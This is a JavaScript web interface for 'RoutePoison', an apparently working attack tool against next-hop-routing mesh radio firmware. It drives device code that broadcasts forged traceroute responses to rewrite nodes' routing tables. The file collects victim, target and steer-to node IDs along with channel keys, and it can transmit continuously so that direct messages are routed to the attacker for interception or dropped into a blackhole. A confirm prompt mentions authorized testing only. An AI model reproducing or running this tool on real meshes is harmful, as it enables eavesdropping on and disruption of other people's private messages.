// RoutePoison — web UI, co-located with its device code (routepoison.h/.cpp).
// Broadcasts forged traceroute RESPONSES with an attacker-written route[]
// ([victim, US, target...]): on next-hop-routing firmware (2.6+) every hearer
// after the victim in route[] learns next_hop = US for the tail — steering DMs
// to us (interception) or a dead byte (blackhole). docs/routing-forgery.md.

import { state, el, when } from "@nemanjan00/qrp";
import { api, parseKeyB64, parseNodeId } from "../../web/src/client.js";  // shared transport (HTTP or USB serial) + input parsers
import { nodePicker } from "../../web/src/nodepicker.js";  // searchable node-db typeahead
import { pref, ui, hx, numFromHex } from "../../web/app.js";  // Simplified/Advanced mode + live log + channel-hash 0xNN formatting (import cycle safe — render-time)


const rp = state({
  us: "",        // the node id DMs get steered TO (low byte used; required)
  victim: "",    // poison this node's table (blank = every hearer)
  target: "",    // steer traffic FOR this node (blank = broadcast byte blackhole)
  interval: 2000,
  count: 0,      // 0 = continuous
  channel: 8,
  key: "AQ==",
  running: false,
  status: "",
  sel: -1, // channel-picker selection, so a re-render can't snap back to "(custom)"
});

// Channel/key registry for the picker — fetched from the device (same store the
// Channels/Keys editors use), so picking a channel prefills its hash + key.
// Re-run on every tab activation (view) so Settings edits propagate.
const picker = state({ channels: [], keys: [], err: "" });
function loadPicker() {
  Promise.all([api.getChannels(), api.getKeys()])
    .then(([c, k]) => {
      picker.channels = c.channels || [];
      picker.keys = k.keys || [];
      picker.err = "";
    })
    .catch(() => { picker.err = "channel/key fetch failed"; });
}
loadPicker();
function pickChannel(idx) {
  rp.sel = idx;
  const c = picker.channels[idx];
  if (!c) { rp.status = ""; return; } // "(custom)"
  rp.channel = c.hash || 0;
  const key = picker.keys.find((k) => k.id === c.key_id);
  if (key && key.psk && key.psk.length) {
    rp.key = btoa(String.fromCharCode(...key.psk));
    rp.status = "";
  } else {
    rp.key = "AQ==";
    rp.status = "channel key missing — using default key"; // don't silently substitute
  }
}

async function start() {
  // The device refuses us==0 ("routepoison: need 'us'") — validate it locally.
  const us = parseNodeId(rp.us);
  if (us == null) { rp.status = "need 'us' (the id traffic is steered to, hex)"; return; }
  // Blank victim/target = any hearer / blackhole (intended); a non-empty typo
  // must not silently become id 0.
  let victim = 0;
  if (rp.victim) { const v = parseNodeId(rp.victim); if (v == null) { rp.status = "victim: not hex (leave blank for any hearer)"; return; } victim = v; }
  let target = 0;
  if (rp.target) { const t = parseNodeId(rp.target); if (t == null) { rp.status = "target: not hex (leave blank for blackhole)"; return; } target = t; }
  let key;
  try { key = parseKeyB64(rp.key); } catch (e) { rp.status = e.message; return; }
  if (!window.confirm("Poison next-hop tables?\nForged traceroutes steer DMs toward your byte (or a blackhole). Only on a mesh you are authorized to test.")) return;
  rp.status = "";
  try {
    await api.routePoison({
      us,
      victim,
      target,
      channel: rp.channel | 0,
      key,
      count: Math.max(0, rp.count | 0),
      interval_ms: Math.max(100, rp.interval | 0),  // floor so a 0/typo can't hot-loop TX
    });
    rp.running = true;
  } catch (e) { rp.status = "send failed: " + (e && e.message ? e.message : e); }
}

async function stop() {
  try {
    await api.routePoison({ stop: true });
    rp.running = false; // only on success — a failed stop keeps the honest "running" state
  } catch (e) { rp.status = "stop failed: " + (e && e.message ? e.message : e); }
}

// Live tail of this tool's device log lines (the bus LOG stream).
function logTail(prefix) {
  return el("div", {}, () => {
    const lines = ui.logs.filter((l) => l.text.startsWith(prefix)).slice(-25);
    if (!lines.length) return el("p", { class: "dim" }, "no " + prefix + " log lines yet");
    return el("div", { class: "console", style: "max-height:11rem" },
      lines.map((l) => el("div", { class: "logline" }, [el("span", { class: "log-msg" }, l.text)])));
  });
}

function view() {
  loadPicker(); // tab activation — pick up channel/key edits made in Settings
  return el("div", { class: "blast" }, [
    el("div", { class: "section-title" }, "ROUTE POISON"),
    el("p", { class: "dim" }, "forged traceroute responses rewrite next_hop tables — route[] = [victim, US, target] makes hearers route DMs for the target via us (or a blackhole)"),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "us hex (steer to)"),
      el("input", { class: "blast-in", placeholder: "!1234abcd — usually us", spellcheck: "false", bind: [rp, "us"] }),
    ]),
    nodePicker(rp, "us", { label: "steer-to id from node db" }),
    nodePicker(rp, "victim", { label: "victim from node db", chanField: "channel", keyField: "key" }),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "victim hex"),
      el("input", { class: "blast-in", placeholder: "(any hearer)", spellcheck: "false", bind: [rp, "victim"] }),
      el("span", { class: "keylbl" }, "target hex"),
      el("input", { class: "blast-in", placeholder: "(blackhole)", spellcheck: "false", bind: [rp, "target"] }),
    ]),
    nodePicker(rp, "target", { label: "target from node db" }),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "interval ms"),
      el("input", { class: "blast-in sm", bind: [rp, "interval"] }),
      el("span", { class: "keylbl" }, "count (0=continuous)"),
      el("input", { class: "blast-in sm", bind: [rp, "count"] }),
    ]),
    el("div", {}, () => el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "channel"),
      el("select", { class: "blast-in", value: () => String(rp.sel), onchange: (e) => pickChannel(+e.target.value) }, [
        el("option", { value: "-1" }, "(custom)"),
        ...picker.channels.map((c, i) => el("option", { value: String(i) }, c.name || "(unnamed)")),
      ]),
      el("button", { class: "btn", onclick: loadPicker, title: "reload channels" }, "↻"),
      el("span", { class: "warn" }, () => picker.err),
    ])),
    // Advanced only: the channel dropdown above already prefills hash + key.
    when(() => pref.advanced, () => el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "channel hash"),
      el("input", { class: "blast-in sm", spellcheck: "false", value: () => "0x" + hx(rp.channel & 0xff, 2),
        onchange: (e) => { const v = numFromHex(e.target.value); if (v !== null) rp.channel = v & 0xff; } }),
      el("span", { class: "keylbl" }, "key (base64)"),
      el("input", { class: "blast-in", bind: [rp, "key"] }),
    ])),
    el("div", { class: "blast-row" }, [
      el("button", { class: () => "btn go" + (rp.running ? " on" : ""), onclick: start }, "start poison"),
      el("button", { class: "btn", onclick: stop }, "stop"),
      el("span", { class: () => "blast-stat" + (rp.running ? " on" : "") }, () => rp.status || (rp.running ? "● poisoning" : "idle")),
    ]),
    el("div", { class: "section-title" }, "DEVICE LOG"),
    logTail("routepoison:"),
  ]);
}

export default { id: "routepoison", label: "route poison", view };
